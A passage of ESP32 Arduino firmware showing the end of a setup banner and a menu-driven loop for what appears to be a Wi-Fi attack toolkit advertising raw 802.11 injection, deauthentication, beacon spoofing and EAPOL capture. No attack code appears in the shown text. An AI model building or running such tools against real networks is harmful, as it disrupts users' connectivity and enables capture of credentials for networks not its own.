  Serial.println(F("  ║   raw 802.11 injection · deauth · beacon · EAPOL      ║"));
  Serial.println(F("  ╚══════════════════════════════════════════════════════╝"));
  Serial.printf("   Source MAC : %s\n", macAddress.c_str());
  Serial.printf("   Heap       : %lu B\n", esp_get_free_heap_size());
  Serial.printf("   SDK        : %s\n", esp_get_idf_version());
  Serial.println();
  Serial.println(F("  Modules loaded : 11"));
  Serial.println(F("  Type a number, or H for help."));

  digitalWrite(LED_PIN, LOW);
  delay(200);
}


// ═══════════════════════════════════════════════════════════════
//  LOOP  —  the menu is the whole program, loop() is the shell
// ═══════════════════════════════════════════════════════════════

void loop() {
  // Shell prompt handling: any bytes arriving between modules are
  // simply drained so a half-typed command never corrupts the next
  // module's readLine().
  while (Serial.available()) Serial.read();
  rxLen = 0; lineReady = false;

  runMenu();

  // Small settle time before the next menu pass
  delay(50);
  Serial.print(F("\n  ESP32> "));
}
